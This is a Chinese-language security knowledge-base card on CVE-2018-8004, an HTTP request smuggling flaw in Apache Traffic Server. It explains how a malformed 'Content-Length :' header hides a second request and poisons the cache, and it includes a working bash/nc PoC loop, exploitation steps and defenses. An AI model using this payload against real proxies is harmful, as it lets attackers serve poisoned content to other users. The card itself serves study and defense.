---
id: web-generic-http-smuggling-ats-header-name-space-cl-cache-poisoning
title: Apache Traffic Server 接受冒号前带空格的 Content-Length 而后端忽略（CVE-2018-8004）：隐藏请求体 + 不完整请求吸收后续查询 + 缓存投毒
type: scenario
domain: web
path: web/generic/http-smuggling
technique: ats-header-name-space-cl-differential-cache-poisoning
tags:
- web
- http-smuggling
- ats
- traffic-server
- cache-poisoning
- content-length
- header-parsing
- request-splitting
- cve
cve:
- CVE-2018-8004
affected_versions: Apache Traffic Server 6.0.0–6.2.2、7.0.0–7.1.3（原文通告标记；7.1.4/6.2.3 修复）
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1262
  verified_at: '2026-12-14T17:16:02+08:00'
  notes: '已对照原文核对：受影响版本 6.0.0–6.2.2、7.0.0–7.1.3（7.1.4/6.2.3 修复）与原文通告一致；PoC（Content-Length :117 + 无 CRLF 的 Dummy-unterminated: 吸收下一查询 + 9 次循环投毒、X-Location-echo 回显证据）与原文一致。已修正失效 wikilink：本文 NULL 变体无独立卡，改指向 huge-header 卡的同类畸形行触发面。未验证点：未在本环境搭 Docker 复现。'
url: /docs/web/generic/http-smuggling/web-generic-http-smuggling-ats-header-name-space-cl-cache-poisoning/
draft: false
kb_aliases:
- ATS 头名空格 CL 走私
- Content-Length 冒号前空格
- ATS 缓存投毒
- 不完整请求吸收下一查询
- CVE-2018-8004
---

## 一句话结论

ATS 会把头名与冒号之间带空格的 `Content-Length :117` 当作合法 Content-Length 解析并原样转发，而 Nginx 等后端按 RFC 将其视为非法头忽略；于是 ATS 按 CL 把请求体（内含隐藏请求）转发给后端，后端却认为首请求没有 body、把这段字节当作新的请求处理。隐藏请求故意缺少结尾 CRLF 以吸收下一个受害者查询，ATS 再把隐藏请求的响应缓存到首请求的缓存键上，实现缓存投毒。

## 原理

- **解析差异**：RFC 7230 要求头名与冒号之间不能有空白，`Content-Length :117` 是非法头；ATS 接受这种写法（CVE-2018-8004 的 #3192 相关缺陷）并把它当作有效 CL，Nginx 则忽略非法头、认为请求无 body。
- **隐藏请求藏在 body 里**：攻击者发一个 GET，带 `Content-Length :117`（注意冒号前空格）与一个约 117 字节的"body"，body 的前部是完整的第二条请求 `GET /index.html?INJECTED=1 HTTP/1.1` + Host + 头。
- **不完整请求吸收后续查询**：隐藏请求的最后一行故意不带 `\r\n`（如 `Dummy-unterminated:`）。Nginx 在 keep-alive 连接上收到这个不完整请求后继续等待，随后 ATS 转发的任意下一个查询会被拼接进来，补完这条隐藏请求——这是经典的"不完整请求 + 下一查询填充"走私技术。
- **缓存投毒**：ATS 缓存的是第一条查询 URL 的响应，但由于请求边界错位，实际写入缓存的是隐藏查询 `/index.html?INJECTED=i` 的响应（响应头 `X-Location-echo` 可回显被替换的查询行）；后续无辜用户请求同一缓存键时直接命中被投毒的响应。
- **为什么成立**：前端（ATS）与后端（Nginx）对非法头名的处理方向相反，且 ATS 与后端复用 keep-alive 连接；攻击者用流水线重复投递即可命中缓存键。

## 触发条件

- 受影响版本 ATS 作为反向代理/缓存，后端为忽略冒号前空格头名的服务器（原文 Nginx）；
- ATS 与后端复用 keep-alive 连接，且 ATS 缓存 GET 响应；
- 攻击者可发送原始字节并按序投递多条查询（流水线/重复请求）；
- 后端对不完整请求保持连接等待后续字节。

## 利用步骤

1. 构造首查询：`GET /does-not-exists.html?cache=<i> HTTP/1.1` + Host + `Cache-Control: max-age=200` + `X-info: ...` + `Content-Length :117`（冒号前空格）+ 空行。
2. body 放入隐藏请求：`GET /index.html?INJECTED=<i> HTTP/1.1` + Host + `X-info: ...` + 最后一行 `Dummy-unterminated:`（无 CRLF）。
3. 用 `nc` 直连 ATS 发送（如端口 8007），重复多次以命中缓存键。
4. 观察响应：最后一条查询的响应出现 `X-Location-echo: /index.html?INJECTED=3` 之类，说明第二个响应被隐藏查询替换；原文实测 9 次投递得到 6 个 404 与 3 个 200。
5. 随后正常请求 `GET /does-not-exists.html?cache=<i>` 应命中被投毒的缓存响应。

## PoC

```bash
for i in {1..9} ;do
printf 'GET /does-not-exists.html?cache='$i' HTTP/1.1\r\n'\
'Host: dummy-host7.example.com\r\n'\
'Cache-Control: max-age=200\r\n'\
'X-info: evil 1.5 query, bad CL header\r\n'\
'Content-Length :117\r\n'\
'\r\n'\
'GET /index.html?INJECTED='$i' HTTP/1.1\r\n'\
'Host: dummy-host7.example.com\r\n'\
'X-info: evil poisoning query\r\n'\
'Dummy-unterminated:'\
|nc -q 1 127.0.0.1 8007
done
```

```text
# 观察到的响应头（节选）
X-Location-echo: /index.html?INJECTED=3
```

说明：原文在 ATS 7.1.1 + Nginx 环境实测投毒成功；经 HaProxy（端口 8001）前置时该畸形头被拦截，需要其它走私原语先隐藏非法语法。

## 变体与关联

- 变体：`Content-Length :` 可换成 `Transfer-encoding :chunked` 等其它冒号前空格的畸形头，取决于前后端各自的接受策略；头名中的空格也可换成 tab 等空白。
- 关联：[[web-generic-http-smuggling-netty-header-name-space-cl-te]]（同一类"头名冒号前空格"解析差异，方向相反：前端忽略畸形 TE、后端接受）；[[web-generic-http-smuggling-ats-huge-header-request-splitting]]（同 CVE 的另一拆分触发面；NULL 字节截断 header 值属同类畸形行触发）。
- 关联：[[web-generic-http-smuggling-cl-te-basic-chunk-prefix]]、[[web-generic-http-smuggling-te-cl-basic-chunk-prefix]]（不完整请求 + 后续查询填充的通用走私原理）。
- 边界：前端拒绝冒号前空格、后端同样接受该畸形头、不复用连接或缓存被禁用时失效。

## 检测与防御

- 检测：请求中出现头名与冒号之间有空格/tab 的头（尤其 `Content-Length :`、`Transfer-Encoding :`）；同一连接上后端把 body 字节解析成新请求；缓存中出现与首请求 URL 不匹配的响应（`X-Location-echo` 等回显差异）。
- 防御：升级 ATS 到修复版本；严格按 RFC 拒绝头名与冒号间的空白；前端不转发非法头、规范化后再转发；禁用前后端连接复用；对带 body 的 GET 直接拒绝。
